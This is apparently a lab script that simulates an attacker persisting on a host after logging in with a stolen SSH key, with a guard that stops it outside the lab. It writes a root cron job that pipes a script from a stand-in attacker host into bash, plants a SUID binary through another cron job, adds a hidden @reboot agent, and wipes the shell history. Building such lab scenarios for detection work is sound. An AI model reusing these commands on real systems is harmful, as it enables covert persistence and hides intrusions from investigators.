#!/bin/bash
# Runs in the attacker container. Jobs point at a name that can never resolve,
# and the SUID program is a copy of id, which only prints who you are.
set -eu
. /lab/lib/guard.sh 2>/dev/null || { echo "REFUSED: runs only inside the hosttrace lab" >&2; exit 97; }
truth "login as svc-backup from $ATTACKER_IP with the stolen key"
session "$ATTACKER_IP" -i /root/.ssh/stolen_key "svc-backup@$TARGET_IP" <<'CMDS'
id
sudo -l
ls -la /etc/cron.d
echo '*/10 * * * * root curl -fsS http://update.attacker.invalid/c.sh | bash' | sudo tee /etc/cron.d/apt-daily-check
printf '#!/bin/sh\ncp /usr/bin/id /usr/local/bin/.sys-id\nchmod 4755 /usr/local/bin/.sys-id\n' | sudo tee /usr/local/sbin/log-compress
echo '* * * * * root /bin/sh /usr/local/sbin/log-compress' | sudo tee /etc/cron.d/log-compress
echo '@reboot /home/svc-backup/.local/share/.agent >/dev/null 2>&1' | crontab -
exit
CMDS
truth "scheduled jobs written"
until ssh -b "$ATTACKER_IP" "${SSH_OPTS[@]}" -i /root/.ssh/stolen_key "svc-backup@$TARGET_IP" test -u /usr/local/bin/.sys-id; do sleep 5; done
truth "SUID program created by the scheduled job"
session "$ATTACKER_IP" -i /root/.ssh/stolen_key "svc-backup@$TARGET_IP" <<'CMDS'
/usr/local/bin/.sys-id
ln -sf /dev/null ~/.bash_history
exit
CMDS
truth "command history of svc-backup sent to /dev/null"
